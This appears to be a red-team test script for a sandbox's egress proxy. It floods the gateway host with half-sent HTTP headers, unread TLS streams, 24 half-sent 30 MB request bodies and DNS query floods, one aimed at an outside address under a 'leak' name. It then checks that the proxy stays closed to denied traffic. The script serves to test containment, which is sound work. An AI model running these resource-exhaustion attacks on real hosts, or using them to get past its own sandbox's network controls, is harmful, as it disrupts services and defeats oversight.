# Tries to take the memory of the host, which has the proxy, the resolver and the log.
from red import *

import resource
import threading
import time

limit = resource.getrlimit(resource.RLIMIT_NOFILE)[1]
resource.setrlimit(resource.RLIMIT_NOFILE, (limit, limit))
attempt("allowed", "GET", "https://registry.npmjs.org/before")
held = []
enough = threading.Event()


def hold(what):
    """Opens connections until no more come about, and leaves them in a state in which the proxy has to keep something."""
    count = 0
    while count < 600 and not enough.is_set():
        try:
            stream = what()
        except (OSError, ssl.SSLError):
            break
        held.append(stream)
        count += 1


def half_a_head(port):
    stream = tcp(GATEWAY, port, 3)
    stream.sendall(b"GET http://registry.npmjs.org/ HTTP/1.1\r\nX: " + b"a" * 60_000)
    return stream


context = ssl.create_default_context()


def unread(port):
    """An endless answer nobody reads."""
    stream = tls("registry.npmjs.org", tcp(GATEWAY, port, 5), context=context)
    stream.sendall(b"GET /endless HTTP/1.1\r\nHost: registry.npmjs.org\r\n\r\n")
    return stream


def half_a_body():
    stream = tls("api.anthropic.com", tcp(GATEWAY, 3128, 5), context=context)
    head = f"POST /v1/messages HTTP/1.1{CRLF}Host: api.anthropic.com{CRLF}Content-Length: 33000000{CRLF}{CRLF}"
    held.append(stream)
    try:
        stream.sendall(head.encode() + b"[" + b" " * 30_000_000)
    except OSError:
        pass  # the proxy does not take any more: only so many bodies are in memory at a time


# The bodies first: the other connections would leave no room for them.
bodies = [threading.Thread(target=half_a_body, daemon=True) for _ in range(24)]
others = [threading.Thread(target=hold, args=(what,), daemon=True)
          for what in [lambda: unread(80), lambda: unread(443), lambda: unread(3128), lambda: half_a_head(80)] * 4]
for thread in bodies:
    thread.start()
time.sleep(5)
for thread in others:
    thread.start()
say("flooding")


def names():
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    query = struct.pack(">HHHHHH", 7, 0x0100, 1, 0, 0, 0) + b"\4leak\7example\0\0\1\0\1"
    until = time.monotonic() + 15
    while time.monotonic() < until:
        try:
            udp.sendto(query, (GATEWAY, 53))
            udp.sendto(query, ("45.0.0.66", 9999))
        except OSError:
            pass


noise = [threading.Thread(target=names) for _ in range(4)]
for thread in noise:
    thread.start()
for thread in noise:
    thread.join()
say("flooded", len(held) > 100)
# Then the way out is still there, and still the only one. Whoever still opens connections would take the places that
# become free here, and the requests below would have none.
enough.set()
for thread in others:
    thread.join()
for stream in held:
    stream.close()
time.sleep(2)
attempt("still-allowed", "GET", "https://registry.npmjs.org/after")
attempt("still-denied", "PUT", "https://registry.npmjs.org/after", body="x")
say("done")
